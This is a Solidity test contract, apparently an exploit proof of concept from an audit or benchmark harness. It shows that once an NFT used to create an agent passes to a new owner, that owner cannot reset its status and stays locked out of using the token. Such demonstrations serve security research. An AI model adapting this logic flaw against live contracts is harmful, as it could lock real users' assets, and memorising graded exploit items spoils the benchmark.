// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L06_r1 is ExhibitHarness {
    MockERC721 nft;
    address constant ALICE = address(0xA11CE1);
    address constant BOB = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupNFT();

        bool okBefore = _probeCreate(BOB, keccak256("pidBefore"), 456);
        assertTrue(okBefore, "before probe should succeed");

        vm.prank(ALICE);
        blueprint.createAgentWithNFT(keccak256("pidAlice"), "proposal", address(0), "url", 123);

        // Simulate transfer of NFT 123 to Bob (MockERC721 transferFrom is a no-op, so mint overwrites owner)
        nft.mint(BOB, 123);

        // Bob attempts self-reset -> should revert due to onlyOwner
        vm.prank(BOB);
        (bool resetOk,) = address(blueprint).call(
            abi.encodeWithSignature("resetAgentCreationStatus(address,uint256)", BOB, 123)
        );
        assertFalse(resetOk, "Bob should not be able to self-reset");

        bool okAfter = _probeCreate(BOB, keccak256("pidAfter"), 123);
        assertFalse(okAfter, "after probe should revert (token id locked)");
    }

    function _setupNFT() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(BOB, 456);
        nft.mint(ALICE, 123);
    }

    function _probeCreate(address user, bytes32 pid, uint256 tokenId) private returns (bool) {
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid, "proposal", address(0), "url", tokenId
        );
        vm.startPrank(user);
        bool ok = _probe("createAgentWithNFT", address(blueprint), data);
        vm.stopPrank();
        return ok;
    }
}
